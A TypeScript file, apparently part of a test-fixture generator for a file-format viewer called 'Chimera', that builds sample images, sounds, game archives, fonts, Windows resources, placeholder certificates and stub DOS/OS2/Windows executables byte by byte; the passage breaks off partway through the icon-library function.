/** The test card as five Amiga bit planes: plane n holds bit n of each pixel, the leftmost in bit 7. */
function planes(pixels: Uint8Array): Uint8Array {
    const out = new Uint8Array(40000);
    for (let i = 0; i < 64000; i++) for (let p = 0; p < 5; p++) if ((pixels[i] >> p) & 1) out[p * 8000 + (i >> 3)] |= 0x80 >> (i & 7);
    return out;
}

/** An Amiga palette: 32 colors, each a big-endian 0RGB of 4 bits a channel. */
function amigaPalette(): number[] {
    const p6 = palette6();
    return Array.from({ length: 32 }, (_, i) => {
        const [r, g, b] = [p6[i * 3] >> 2, p6[i * 3 + 1] >> 2, p6[i * 3 + 2] >> 2];
        return [r, (g << 4) | b];
    }).flat();
}

/** An old CMP: the size, the type, the decoded size for the LZW types, the picture. */
function cmp(type: number, body: ArrayLike<number>): Uint8Array {
    const rest = [type, ...(type === 3 || type === 6 ? u16(64000) : []), ...Array.from(body)];
    return bytes(u16(rest.length), rest);
}

/** Two pixels a byte, the left one high. */
const pack4 = (p: Uint8Array) => Uint8Array.from({ length: p.length / 2 }, (_, i) => (p[i * 2] << 4) | p[i * 2 + 1]);

/**
 * zlib's format with the data stored, not compressed: blocks of up to 65,535 bytes, each with its length, then a checksum.
 * (Compressing would tie the bytes to a zlib version, and the committed samples have to come out the same everywhere.)
 */
function zlibStored(data: Uint8Array): number[] {
    const out = [0x78, 0x01];
    for (let i = 0; i < data.length || i === 0; i += 65535) {
        const n = Math.min(65535, data.length - i);
        out.push(i + n >= data.length ? 1 : 0, ...u16(n), ...u16(~n & 0xffff), ...data.subarray(i, i + n));
        if (!data.length) break;
    }
    let [a, b] = [1, 0];
    for (const v of data) {
        a = (a + v) % 65521;
        b = (b + a) % 65521;
    }
    return [...out, ...be32(((b << 16) | a) >>> 0)];
}

/** A PNG chunk: its length, type, data and the CRC of its type and data. */
function pngChunk(type: string, body: ArrayLike<number>): number[] {
    const typed = [...text(type), ...Array.from(body)];
    let c = 0xffffffff;
    for (const v of typed) {
        c ^= v;
        for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    }
    return [...be32(body.length), ...typed, ...be32((c ^ 0xffffffff) >>> 0)];
}

const PNG_SIGNATURE = [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a];

/** PNG: RGB, 8 bits a channel, the data stored (see zlibStored). */
function png(width: number, height: number, rgb: (x: number, y: number) => [number, number, number]): Uint8Array {
    const raw: number[] = [];
    for (let y = 0; y < height; y++) {
        raw.push(0);
        for (let x = 0; x < width; x++) raw.push(...rgb(x, y));
    }
    return bytes(PNG_SIGNATURE, pngChunk('IHDR', [...be32(width), ...be32(height), 8, 2, 0, 0, 0]), pngChunk('IDAT', zlibStored(Uint8Array.from(raw))), pngChunk('IEND', []));
}

/**
 * Rows filtered as the PNG spec says, each with the filter `pick` gives its number: every byte stored as its difference
 * from the byte to its left (Sub), above (Up), their average (Average) or Paeth's pick of the three (Paeth).
 */
function pngFilter(rows: Uint8Array[], bpp: number, pick: (row: number) => number): number[] {
    const out: number[] = [];
    rows.forEach((line, r) => {
        const up = r ? rows[r - 1] : new Uint8Array(line.length);
        const filter = pick(r);
        out.push(filter);
        line.forEach((x, i) => {
            const [a, b, c] = [i >= bpp ? line[i - bpp] : 0, up[i], i >= bpp ? up[i - bpp] : 0];
            const p = a + b - c;
            const paeth = Math.abs(p - a) <= Math.abs(p - b) && Math.abs(p - a) <= Math.abs(p - c) ? a : Math.abs(p - b) <= Math.abs(p - c) ? b : c;
            out.push((x - [0, a, b, (a + b) >> 1, paeth][filter]) & 0xff);
        });
    });
    return out;
}

/**
 * A PNG of the 64 × 40 test card in 16 colors, 4 bits a pixel, interlaced (Adam7), with the rows filtered every way in
 * turn; color 0 transparent. Around it, every common chunk: sBIT, gAMA, cHRM, PLTE, tRNS, bKGD, hIST, pHYs, tIME, and
 * text three ways (tEXt, zTXt, and iTXt in German). The picture data is split across two IDAT chunks.
 */
function palettePng(): Uint8Array {
    const [width, height] = [64, 40];
    const card = testCard(width, height);
    const pal = palette6();
    const adam7 = [
        [0, 0, 8, 8],
        [4, 0, 8, 8],
        [0, 4, 4, 8],
        [2, 0, 4, 4],
        [0, 2, 2, 4],
        [1, 0, 2, 2],
        [0, 1, 1, 2],
    ];
    const raw: number[] = [];
    for (const [x0, y0, dx, dy] of adam7) {
        const rows: Uint8Array[] = [];
        for (let y = y0; y < height; y += dy) {
            const pixels: number[] = [];
            for (let x = x0; x < width; x += dx) pixels.push(card[y * width + x]);
            if (pixels.length % 2) pixels.push(0);
            rows.push(Uint8Array.from({ length: pixels.length / 2 }, (_, i) => (pixels[i * 2] << 4) | pixels[i * 2 + 1]));
        }
        raw.push(...pngFilter(rows, 1, (r) => r % 5));
    }
    const zlib = zlibStored(Uint8Array.from(raw));
    const half = zlib.length >> 1;
    const plte = Array.from({ length: 16 * 3 }, (_, i) => (pal[i] << 2) | (pal[i] >> 4));
    const counts = Array.from({ length: 16 }, (_, c) => card.filter((v) => v === c).length);
    const most = Math.max(...counts);
    const zero = [0];
    return bytes(
        PNG_SIGNATURE,
        pngChunk('IHDR', [...be32(width), ...be32(height), 4, 3, 0, 0, 1]),
        pngChunk('sBIT', [6, 6, 6]),
        pngChunk('gAMA', be32(45455)),
        pngChunk('cHRM', [31270, 32900, 64000, 33000, 30000, 60000, 15000, 6000].flatMap(be32)),
        pngChunk('PLTE', plte),
        pngChunk('tRNS', [0]),
        pngChunk('bKGD', [15]),
        pngChunk(
            'hIST',
            counts.flatMap((c) => u16be(Math.round((c * 65535) / most)))
        ),
        pngChunk('pHYs', [...be32(2835), ...be32(2835), 1]),
        pngChunk('tIME', [...u16be(2026), 12, 2, 9, 30, 0]),
        pngChunk('tEXt', [...text('Title'), ...zero, ...text('Test card')]),
        pngChunk('zTXt', [...text('Comment'), ...zero, 0, ...zlibStored(enc.encode('Sixteen EGA colors.\nColor 0 is transparent.'))]),
        pngChunk('iTXt', [...text('Description'), ...zero, 0, 0, ...text('de'), ...zero, ...text('Beschreibung'), ...zero, ...text('Ein Testbild in 16 Farben, 64 × 40 groß.')]),
        pngChunk('IDAT', zlib.slice(0, half)),
        pngChunk('IDAT', zlib.slice(half)),
        pngChunk('IEND', [])
    );
}

// Sounds

/** A tone, as unsigned 8-bit samples. */
function tone8(count: number, period = 25): number[] {
    return Array.from({ length: count }, (_, i) => 128 + Math.round(100 * Math.sin((2 * Math.PI * i) / period)));
}

/** VOC: the 26-byte header (version 1.10), then blocks of a type and a 3-byte size. */
function voc(blocks: [number, number[]][]): Uint8Array {
    const version = 0x010a;
    const header = [...text('Creative Voice File\x1a'), ...u16(26), ...u16(version), ...u16((~version + 0x1234) & 0xffff)];
    return bytes(
        header,
        blocks.flatMap(([type, body]) => [type, body.length & 0xff, (body.length >> 8) & 0xff, body.length >> 16, ...body]),
        [0]
    );
}

/** AUD: the 12-byte header, then chunks of [stored, decoded size], each marked 0xDEAF. */
function aud(rate: number, flags: number, compression: number, chunks: [number[], number][]): Uint8Array {
    const body = chunks.flatMap(([data, out]) => [...u16(data.length), ...u16(out), ...u32(0xdeaf), ...data]);
    return bytes(u16(rate), u32(body.length), u32(chunks.reduce((n, [, out]) => n + out, 0)), [flags, compression], body);
}

/** WAV: a RIFF of a format chunk and the samples. */
function wav(rate: number, samples: number[]): Uint8Array {
    const fmt = [...u16(1), ...u16(1), ...u32(rate), ...u32(rate), ...u16(1), ...u16(8)];
    const body = [...text('WAVE'), ...text('fmt '), ...u32(fmt.length), ...fmt, ...text('data'), ...u32(samples.length), ...samples, ...(samples.length & 1 ? [0] : [])];
    return bytes(text('RIFF'), u32(body.length), body);
}

// Animations

/** A format 40 delta of the whole frame: runs of up to 127 bytes to XOR in, then the end. */
function format40(xor: Uint8Array): number[] {
    const out: number[] = [];
    for (let i = 0; i < xor.length; i += 127) {
        const n = Math.min(127, xor.length - i);
        out.push(n, ...xor.subarray(i, i + n));
    }
    return [...out, 0x80, 0, 0];
}

/** A small animation's frames: a square moving across a 32 × 16 strip. */
function strip(count: number): Uint8Array[] {
    return Array.from({ length: count }, (_, f) => {
        const p = new Uint8Array(32 * 16).fill(1);
        for (let y = 4; y < 12; y++) for (let x = 0; x < 8; x++) p[y * 32 + f * 6 + x] = 14;
        return p;
    });
}

/** A WSA in one of its three layouts: each frame the XOR against the one before, as format 40, then LCW. */
function wsa(layout: 'cnc' | 'dune2-100' | 'dune2-107'): Uint8Array {
    const frames = strip(4);
    const bodies = frames.map((f, i) => lcwLiterals(Uint8Array.from(format40(f.map((v, k) => v ^ (i ? frames[i - 1][k] : 0))))));
    const largest = Math.max(...frames.map((f) => format40(f).length));
    const header =
        layout === 'cnc'
            ? [...u16(4), ...u16(0), ...u16(0), ...u16(32), ...u16(16), ...u16(largest), ...u16(0)]
            : [...u16(4), ...u16(32), ...u16(16), ...u16(largest), ...(layout === 'dune2-107' ? u16(0) : [])];
    let at = header.length + (frames.length + 2) * 4;
    const offsets: number[] = [];
    for (const b of bodies) {
        offsets.push(at);
        at += b.length;
    }
    offsets.push(at, 0);
    return bytes(header, offsets.flatMap(u32), bodies.flat());
}

// Archives

/** A Westwood PAK of these files, as its version writes the header. */
function pak(version: 1 | 2 | 3, files: [string, Uint8Array][]): Uint8Array {
    const names = files.map(([n]) => [...text(n), 0]);
    // Version 1's end offset stands alone; version 3's has an empty name after it; versions 2 and 3 end on a 0.
    const headerSize = names.reduce((n, name) => n + 4 + name.length, 0) + (version === 2 ? 0 : version === 1 ? 4 : 5) + (version === 1 ? 0 : 4);
    const header: number[] = [];
    let at = headerSize;
    for (const [i, [, data]] of files.entries()) {
        header.push(...u32(at), ...names[i]);
        at += data.length;
    }
    if (version !== 2) header.push(...u32(at), ...(version === 3 ? [0] : []));
    if (version !== 1) header.push(...u32(0));
    return bytes(header, ...files.map(([, d]) => d));
}

// Tiles and fonts

/** Dune II map tiles: 16 × 16 tiles from the test card, two palettes (one with see-through 0), and which each uses. */
export function icn(): Uint8Array {
    const card = testCard();
    const tiles: number[] = [];
    const count = 8;
    for (let t = 0; t < count; t++) for (let y = 0; y < 16; y++) for (let x = 0; x < 16; x += 2) tiles.push((card[(y + 52) * 320 + t * 16 + x] << 4) | card[(y + 52) * 320 + t * 16 + x + 1]);
    const chunk = (id: string, body: number[]) => [...text(id), ...be32(body.length), ...body, ...(body.length & 1 ? [0] : [])];
    const sset = [...u16(0), ...u32(tiles.length), ...u16(0), ...tiles];
    // Palette 0 is opaque (its first color is dark gray, not 0); palette 1 starts with 0, so the game leaves that color see-through.
    const rpal = [8, ...Array.from({ length: 15 }, (_, i) => i + 1), 0, ...Array.from({ length: 15 }, (_, i) => i + 1)];
    const body = [
        ...chunk('SINF', [2, 2, 3, 4]),
        ...chunk('SSET', sset),
        ...chunk('RPAL', rpal),
        ...chunk(
            'RTBL',
            Array.from({ length: count }, (_, i) => i & 1)
        ),
    ];
    return bytes(text('FORM'), be32(4 + body.length), text('ICON'), body);
}

/**
 * Dune II's ICON.MAP for those 8 tiles: the 26 groups the game reads, each a tile or two (a building, one state of its
 * footprint), then the 0 that ends the index.
 */
export function iconMap(): Uint8Array {
    // How many tiles each group has: 10 that aren't buildings, then the buildings' footprints (OpenDUNE's layouts).
    const sizes = [1, 1, 1, 1, 2, 2, 2, 1, 2, 1, 9, 4, 6, 6, 4, 4, 4, 4, 4, 9, 6, 6, 1, 1, 4, 4];
    const index = [sizes.length + 1];
    const tiles: number[] = [];
    for (const n of sizes) {
        index.push(sizes.length + 2 + tiles.length);
        for (let i = 0; i < n; i++) tiles.push((tiles.length * 3) % 8);
    }
    index.push(0);
    return bytes(...index.map(u16), ...tiles.map(u16));
}

/** The glyphs of "CHIMERA" in a 5 × 7 font, one byte a row (the leftmost pixel in the high bit). */
const GLYPHS: Record<string, number[]> = {
    A: [0x70, 0x88, 0x88, 0xf8, 0x88, 0x88, 0x88],
    C: [0x70, 0x88, 0x80, 0x80, 0x80, 0x88, 0x70],
    E: [0xf8, 0x80, 0x80, 0xf0, 0x80, 0x80, 0xf8],
    H: [0x88, 0x88, 0x88, 0xf8, 0x88, 0x88, 0x88],
    I: [0x70, 0x20, 0x20, 0x20, 0x20, 0x20, 0x70],
    M: [0x88, 0xd8, 0xa8, 0xa8, 0x88, 0x88, 0x88],
    R: [0xf0, 0x88, 0x88, 0xf0, 0xa0, 0x90, 0x88],
};
const glyph = (c: string) => [GLYPHS[c] ? 5 : 0, ...(GLYPHS[c] ?? new Array(7).fill(0))];
const LETTERS = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';

/** RA2's map editor font: 48 bytes of header, then a glyph from "A" to "Z" (the letters not in CHIMERA left empty). */
function foNt(): Uint8Array {
    const first = 65;
    const last = first + LETTERS.length - 1;
    return bytes(text('FoNt'), u32(6), u32(1), u32(7), u32(7), u32(1), u32(8), u32(0x24), u32(0x30), u32(0), u32(first), u32(last), [...LETTERS].flatMap(glyph));
}

/** Nox's: 36 bytes of header, 16-bit first and last characters. */
function tNoF(): Uint8Array {
    return bytes(text('tNoF'), u32(1), u32(6), u32(1), u32(7), u32(1), u32(8), u32(0), u16(65), u16(65 + LETTERS.length - 1), [...LETTERS].flatMap(glyph));
}

// Windows

/**
 * A 16 × 16 icon in 16 colors as Windows stores one: a BITMAPINFOHEADER (the height doubled, for the mask), the 16 colors,
 * the pixels bottom row first at 4 bits each, then the mask, 1 bit each (1: see-through), each row padded to 4 bytes.
 * The picture: a diamond of color 12 on 1, with its corners see-through.
 */
export function iconDib(): number[] {
    const p6 = palette6();
    const colors = Array.from({ length: 16 }, (_, i) => [p6[i * 3 + 2] << 2, p6[i * 3 + 1] << 2, p6[i * 3] << 2, 0]).flat();
    const inside = (x: number, y: number) => Math.abs(x - 7.5) + Math.abs(y - 7.5) <= 8;
    const color = (x: number, y: number) => (Math.abs(x - 7.5) + Math.abs(y - 7.5) <= 4 ? 12 : 1);
    const rows: number[] = [];
    const mask: number[] = [];
    for (let y = 15; y >= 0; y--) {
        for (let x = 0; x < 16; x += 2) rows.push((inside(x, y) ? color(x, y) << 4 : 0) | (inside(x + 1, y) ? color(x + 1, y) : 0));
        let bits = 0;
        for (let x = 0; x < 16; x++) if (!inside(x, y)) bits |= 0x8000 >> x;
        mask.push(bits >> 8, bits & 0xff, 0, 0);
    }
    return [...u32(40), ...u32(16), ...u32(32), ...u16(1), ...u16(4), ...u32(0), ...u32(rows.length + mask.length), ...u32(0), ...u32(0), ...u32(0), ...u32(0), ...colors, ...rows, ...mask];
}

/**
 * A resource file (.res) as a resource compiler writes one, from this script:
 *
 *     1 ICON "diamond.ico"                       (the 16 × 16 icon of iconDib, as icon #1 and its group #1)
 *     STRINGTABLE { 100 "Hello" }                (in block #7, strings 96 to 111)
 *     100 DIALOG 0, 0, 160, 60
 *     STYLE WS_CAPTION | WS_VISIBLE | DS_SETFONT
 *     CAPTION "About"
 *     FONT 8, "MS Shell Dlg"
 *     { ICON 1, -1, 10, 10, 20, 20
 *       LTEXT "Chimera", -1, 40, 14, 100, 8
 *       DEFPUSHBUTTON "OK", 1, 55, 40, 50, 14 }
 *
 * An empty entry first, then each resource: its header (sizes, type, name, then version, flags, language) and data, on
 * 4-byte boundaries. English (US).
 */
export function resourceFile(): Uint8Array {
    const pad4 = (b: number[]) => [...b, ...new Array((4 - (b.length % 4)) % 4).fill(0)];
    const wide = (s: string) => [...[...s].flatMap((c) => u16(c.charCodeAt(0))), 0, 0];
    const entry = (type: number, name: number, data: number[]) =>
        pad4([...u32(data.length), ...u32(32), ...u16(0xffff), ...u16(type), ...u16(0xffff), ...u16(name), ...u32(0), ...u16(0x1030), ...u16(0x409), ...u32(0), ...u32(0), ...data]);
    const empty = [...u32(0), ...u32(32), ...u16(0xffff), ...u16(0), ...u16(0xffff), ...u16(0), ...new Array(16).fill(0)];
    const icon = iconDib();
    const group = [...u16(0), ...u16(1), ...u16(1), 16, 16, 16, 0, ...u16(1), ...u16(4), ...u32(icon.length), ...u16(1)];
    // Strings 96 to 111: four empty, "Hello" (100), eleven empty.
    const strings = [...new Array(4 * 2).fill(0), ...u16(5), ...[...'Hello'].flatMap((c) => u16(c.charCodeAt(0))), ...new Array(11 * 2).fill(0)];
    const control = (style: number, x: number, y: number, w: number, h: number, id: number, cls: number, label: number[]) =>
        pad4([...u32(style), ...u32(0), ...u16(x), ...u16(y), ...u16(w), ...u16(h), ...u16(id), ...u16(0xffff), ...u16(cls), ...label, ...u16(0)]);
    const VISIBLE = 0x10000000;
    const dialog = [
        ...pad4([...u32(0x00c00000 | VISIBLE | 0x40), ...u32(0), ...u16(3), ...u16(0), ...u16(0), ...u16(160), ...u16(60), ...u16(0), ...u16(0), ...wide('About'), ...u16(8), ...wide('MS Shell Dlg')]),
        ...control(VISIBLE | 3, 10, 10, 20, 20, 0xffff, 0x82, [...u16(0xffff), ...u16(1)]),
        ...control(VISIBLE, 40, 14, 100, 8, 0xffff, 0x82, wide('Chimera')),
        ...control(VISIBLE | 1, 55, 40, 50, 14, 1, 0x80, wide('OK')),
    ];
    return Uint8Array.from([...empty, ...entry(3, 1, icon), ...entry(14, 1, group), ...entry(6, 7, strings), ...entry(5, 100, dialog)]);
}

// Signatures and certificates, in DER: each value its tag, its length (one byte under 128, else 0x81, 0x82 or 0x83 and
// the length), and its contents.
export const der = (tag: number, ...contents: number[][]) => {
    const body = contents.flat();
    const n = body.length;
    return [tag, ...(n < 0x80 ? [n] : n < 0x100 ? [0x81, n] : n < 0x10000 ? [0x82, n >> 8, n & 0xff] : [0x83, n >> 16, (n >> 8) & 0xff, n & 0xff]), ...body];
};
export const derOid = (oid: string) => {
    const [a, b, ...rest] = oid.split('.').map(Number);
    const base128 = (v: number) => {
        const out = [v & 0x7f];
        for (v = Math.floor(v / 128); v; v = Math.floor(v / 128)) out.unshift((v & 0x7f) | 0x80);
        return out;
    };
    return der(0x06, [a * 40 + b, ...rest.flatMap(base128)]);
};
const derName = (parts: [string, string][]) => der(0x30, ...parts.map(([oid, v]) => der(0x31, der(0x30, derOid(oid), der(0x13, text(v))))));

/**
 * A certificate (X.509 version 3) as a certificate authority issues one, for code signing: serial number 0x1234, signed
 * with SHA-256 and RSA, issued by "Chimera Test CA" to "Chimera Sample" (organization "Chimera", country US), valid
 * from 2020-01-01 to 2030-12-31, a 1,024-bit RSA key (its modulus 0x80 followed by 127 bytes of 0x11; exponent 65537),
 * an extended key usage of code signing, and 32 bytes standing in for the issuer's signature. For tests: `signedWith`
 * changes the algorithm written outside what's signed, `validity` the two times (as UTCTime), and `extensions` replaces
 * the extended key usage (each an Extension's DER; with `v1` too, they're written anyway).
 */
export function certificate({
    v1 = false,
    signedWith = '1.2.840.113549.1.1.11',
    validity = ['200101000000Z', '301231235959Z'],
    extensions,
}: { v1?: boolean; signedWith?: string; validity?: [string, string]; extensions?: number[][] } = {}): number[] {
    const sha256Rsa = der(0x30, derOid('1.2.840.113549.1.1.11'), der(0x05));
    const modulus = der(0x02, [0x00, 0x80, ...new Array(127).fill(0x11)]);
    const key = der(0x30, der(0x30, derOid('1.2.840.113549.1.1.1'), der(0x05)), der(0x03, [0, ...der(0x30, modulus, der(0x02, [1, 0, 1]))]));
    const eku = der(0x30, derOid('2.5.29.37'), der(0x04, der(0x30, derOid('1.3.6.1.5.5.7.3.3'))));
    const tbs = der(
        0x30,
        // Version 1 writes no version, and has no extensions.
        ...(v1 ? [] : [der(0xa0, der(0x02, [2]))]),
        der(0x02, [0x12, 0x34]),
        sha256Rsa,
        derName([['2.5.4.3', 'Chimera Test CA']]),
        der(0x30, der(0x17, text(validity[0])), der(0x17, text(validity[1]))),
        derName([
            ['2.5.4.6', 'US'],
            ['2.5.4.10', 'Chimera'],
            ['2.5.4.3', 'Chimera Sample'],
        ]),
        key,
        ...(extensions ? [der(0xa3, der(0x30, ...extensions))] : v1 ? [] : [der(0xa3, der(0x30, eku))])
    );
    return der(0x30, tbs, der(0x30, derOid(signedWith), der(0x05)), der(0x03, [0, ...new Array(32).fill(0x5a)]));
}

/**
 * A bag of certificates as Internet Explorer 3's softpub.dll keeps one: PKCS #7 signed data alone, without the
 * ContentInfo around it (version 1, no hash algorithms, plain data with nothing in it), holding the certificate above
 * and its version 1 form, and no signers.
 */
export function certificateBag(): Uint8Array {
    return Uint8Array.from(der(0x30, der(0x02, [1]), der(0x31), der(0x30, derOid('1.2.840.113549.1.7.1')), der(0xa0, certificate(), certificate({ v1: true })), der(0x31)));
}

/**
 * An Authenticode signature, as a Windows program carries one (PKCS #7 signed data): the program's SHA-256 hash (32
 * bytes of 0xAB), the certificate above, and its holder's signature, which vouches for the hash, the signing time
 * (2021-06-15 12:00:00 UTC) and the program's name, "Chimera Sample", with 64 bytes standing in for the signature
 * itself. Then, as Windows pads them in a program, zeros to a multiple of 8 bytes.
 */
export function authenticode(): Uint8Array {
    const sha256 = der(0x30, derOid('2.16.840.1.101.3.4.2.1'), der(0x05));
    const content = der(
        0x30,
        derOid('1.3.6.1.4.1.311.2.1.4'),
        der(0xa0, der(0x30, der(0x30, derOid('1.3.6.1.4.1.311.2.1.15'), der(0x30, der(0x03, [0]))), der(0x30, sha256, der(0x04, new Array(32).fill(0xab)))))
    );
    const attribute = (oid: string, value: number[]) => der(0x30, derOid(oid), der(0x31, value));
    const signed = der(
        0xa0,
        attribute('1.2.840.113549.1.9.3', derOid('1.3.6.1.4.1.311.2.1.4')),
        attribute('1.2.840.113549.1.9.5', der(0x17, text('210615120000Z'))),
        attribute(
            '1.3.6.1.4.1.311.2.1.12',
            der(
                0x30,
                der(
                    0xa0,
                    der(
                        0x80,
                        [...'Chimera Sample'].flatMap((c) => [0, c.charCodeAt(0)])
                    )
                )
            )
        ),
        attribute('1.2.840.113549.1.9.4', der(0x04, new Array(32).fill(0xcd)))
    );
    const signer = der(
        0x30,
        der(0x02, [1]),
        der(0x30, derName([['2.5.4.3', 'Chimera Test CA']]), der(0x02, [0x12, 0x34])),
        sha256,
        signed,
        der(0x30, derOid('1.2.840.113549.1.1.1'), der(0x05)),
        der(0x04, new Array(64).fill(0x77))
    );
    const signedData = der(0x30, der(0x02, [1]), der(0x31, sha256), content, der(0xa0, certificate()), der(0x31, signer));
    const info = der(0x30, derOid('1.2.840.113549.1.7.2'), der(0xa0, signedData));
    return Uint8Array.from([...info, ...new Array((8 - (info.length % 8)) % 8).fill(0)]);
}

/**
 * A Linear Executable as Watcom's linker lays one out, LE (or LX with `lx`): a DOS header pointing straight to the
 * linear header (no stub), then its tables (two objects, code and data, a page each; the module's name, PROGRAM, and
 * an exported entry point, START, at the start of the code; two fixups on the code's page, one to the data object and
 * one importing function 5 from DOSCALLS; the imported module's name), then the pages: 4,096 bytes of code (a RET,
 * then the two places the fixups fill) and 16 of data.
 */
export function linearProgram({ lx = false }: { lx?: boolean } = {}): Uint8Array {
    const HEADER = 196;
    const pascal = (s: string) => [s.length, ...text(s)];
    const objects = [...u32(4096), ...u32(0x10000), ...u32(0x2005), ...u32(1), ...u32(1), ...u32(0), ...u32(16), ...u32(0x20000), ...u32(0x2003), ...u32(2), ...u32(1), ...u32(0)];
    const map = lx ? [...u32(0), ...u16(4096), ...u16(0), ...u32(4096), ...u16(16), ...u16(0)] : [0, 0, 1, 0, 0, 0, 2, 0];
    const resident = [...pascal('PROGRAM'), ...u16(0), ...pascal('START'), ...u16(1), 0];
    const entry = [1, 3, ...u16(1), 1, ...u32(0), 0];
    // Page 1: a 32-bit offset at 1 to object 2's start (internal, 8-bit object, 32-bit target); a 32-bit offset at 5 to
    // DOSCALLS's function 5 (by number, 8-bit module, 16-bit number).
    const records = [7, 0x10, ...u16(1), 2, ...u32(0), 7, 0x01, ...u16(5), 1, ...u16(5)];
    const fixupPages = [...u32(0), ...u32(records.length), ...u32(records.length)];
    const imports = pascal('DOSCALLS');
    const at = { objects: HEADER } as Record<string, number>;
    at.map = at.objects + objects.length;
    at.resident = at.map + map.length;
    at.entry = at.resident + resident.length;
    at.fixupPages = at.entry + entry.length;
    at.records = at.fixupPages + fixupPages.length;
    at.imports = at.records + records.length;
    at.names = at.imports + imports.length;
    const tablesEnd = at.names;
    const pagesAt = Math.ceil((0x40 + tablesEnd) / 16) * 16;
    const h = new Array(HEADER).fill(0);
    const set32 = (o: number, v: number) => h.splice(o, 4, ...u32(v));
    h.splice(0, 2, ...text(lx ? 'LX' : 'LE'));
    h.splice(8, 4, ...u16(2), ...u16(1));
    for (const [o, v] of [
        [0x14, 2],
        [0x18, 1],
        [0x1c, 0],
        [0x20, 2],
        [0x24, 16],
        [0x28, 4096],
        [0x2c, lx ? 0 : 16],
        [0x30, fixupPages.length + records.length],
        [0x38, at.fixupPages - at.objects],
        [0x40, at.objects],
        [0x44, 2],
        [0x48, at.map],
        [0x50, at.resident],
        [0x58, at.resident],
        [0x5c, at.entry],
        [0x68, at.fixupPages],
        [0x6c, at.records],
        [0x70, at.imports],
        [0x74, 1],
        [0x78, at.names],
        [0x80, pagesAt],
    ])
        set32(o, v);
    const dos = [...text('MZ'), ...u16(0x40), ...u16(1), ...u16(0), ...u16(4), ...new Array(0x3c - 10).fill(0), ...u32(0x40)];
    const tables = [...h.slice(HEADER), ...objects, ...map, ...resident, ...entry, ...fixupPages, ...records, ...imports];
    const code = [0xc3, ...new Array(4095).fill(0)];
    const data = Array.from({ length: 16 }, (_, i) => i);
    return Uint8Array.from([...dos, ...h, ...tables, ...new Array(pagesAt - 0x40 - HEADER - tables.length).fill(0), ...code, ...data]);
}

/**
 * A Pixel Bender kernel, as Adobe's compiler laid one out: its version, name and maker, a picture to read, the pixel it
 * gives back, and a brightness with its least value; then four instructions that read a pixel and multiply its color.
 */
export function pixelBenderKernel(): Uint8Array {
    const z = (s: string) => [...text(s), 0];
    const float = (v: number) => [...new Uint8Array(new Float32Array([v]).buffer)].reverse();
    return bytes(
        [0xa5, ...u32(1)],
        [0xa4, ...u16(8), ...text('Brighten')],
        [0xa0, 0x0c, ...z('vendor'), ...z('Chimera')],
        [0xa1, 1, 0x02, ...u16(0), 0x0c, ...z('_OutCoord')],
        [0xa3, 0, 4, ...z('source')],
        [0xa1, 2, 0x04, ...u16(1), 0x0f, ...z('result')],
        [0xa1, 1, 0x01, ...u16(0), 0x02, ...z('brightness')],
        [0xa2, 0x01, ...z('minValue'), ...float(0.5)],
        [0x30, ...u16(1), 0xf1, ...u16(0), 0x10, 0], // f1 = sampleNearest(texture 0, f0.xy)
        [0x32, ...u16(2), 0x80, ...float(1.5)], // f2.x = 1.5
        [0x03, ...u16(2), 0x80, ...u16(0), 0x80, 0], // f2.x = f2.x * f0.z
        [0x03, ...u16(1), 0xe2, ...u16(2), 0x00, 0] // f1.xyz = f1.xyz * f2.xxx
    );
}

/**
 * A 32-bit DOS program as DOS/4GW binds one: a DOS program (the extender's loader; here its code is a bare RETF), then
 * a DOS/16M module ("BW", its 176-byte header naming VMM.EXP and where the next part is, a descriptor for each of its two
 * segments, then the segments: 16 bytes standing in for its code, and one place in it to correct), then the program the extender runs, linearProgram's.
 */
export function dos4gwProgram(): Uint8Array {
    const loader = [
        ...text('MZ'),
        ...u16(33),
        ...u16(1),
        ...u16(0),
        ...u16(2),
        ...u16(0),
        ...u16(0xffff),
        ...u16(0),
        ...u16(0x100),
        ...u16(0),
        ...u16(0),
        ...u16(0),
        ...u16(0x1e),
        ...u16(0),
        ...new Array(4).fill(0),
        0xcb,
    ];
    const moduleAt = loader.length;
    const segments = [...u16(15), ...u16(0), 0, 0x9a, ...u16(1), ...u16(5), ...u16(0), 0, 0x92, ...u16(1), ...new Array(16).fill(0x90), ...u16(0x82), ...u16(1), ...u16(4)];
    const size = 0xb0 + segments.length;
    const programAt = moduleAt + size;
    const header = new Array(0xb0).fill(0);
    header.splice(0, 6, ...text('BW'), ...u16(size % 512), ...u16(1));
    header.splice(0x0a, 14, ...[4, 384, 0x80, 0, 0x88, 0, 0x80].flatMap(u16)); // memory in KB, the stack, relocations, where it starts
    header.splice(0x18, 14, ...u16(0x3fff), ...u16(0x818), ...u32(programAt), ...u32(size), ...u16(0x88));
    header.splice(0x30, 12, ...[0x1000, 0, 0x0003, 0, 128 + 16 - 1, 0x80].flatMap(u16));
    header.splice(0x70, 8, ...text('VMM.EXP'), 0);
    return Uint8Array.from([...loader, ...header, ...segments, ...linearProgram()]);
}

/**
 * A Windows 3 icon library: a 16-bit module (MZ, then NE) with no code, holding one icon and the group that lists it,
 * named CHIMERA. As icon editors made them, and as Dune II's DUNE2.ICO is.
 */
export function iconLibrary({ segments = 0 }: { segments?: number } = {}): Uint8Array {
    const icon = iconDib();
    const group = [...u16(0), ...u16(1), ...u16(1), 16, 16, 16, 0, ...u16(1), ...u16(4), ...u32(icon.length), ...u16(1)];
    const shift = 4;
    const align = (n: number) => Math.ceil(n / 16) * 16;
    // Laid out: the MZ header, the NE header at 0x40, the resource table at 0x80, the names, then the resources, 16-byte aligned.
    const resTable = 0x80;
    const resTableLength = 2 + (8 + 12) * 2 + 2 + 1;
    const resident = resTable + resTableLength;
    const name = [7, ...text('CHIMERA'), ...u16(0), 0];
    const after = resident + name.length;
    const groupAt = align(after);
    const iconAt = align(groupAt + group.length);
    const out = new Uint8Array(align(iconAt + icon.length));
    const v = new DataView(out.buffer);
    out.set(text('MZ'), 0);
    v.setUint32(0x3c, 0x40, true);
    const ne = 0x40;
    out.set(text('NE'), ne);
    out.set([5, 1], ne + 2);
    for (const [at, value] of [
        [0x04, after - ne], // the entry table (empty)
        [0x1c, segments],
        [0x22, resTable - ne], // the segment table (empty), where the resources start
        [0x24, resTable - ne],
        [0x26, resident - ne],
        [0x28, after - ne], // module references (none)
        [0x2a, after - ne], // imported names (none)
        [0x32, shift],
    ])
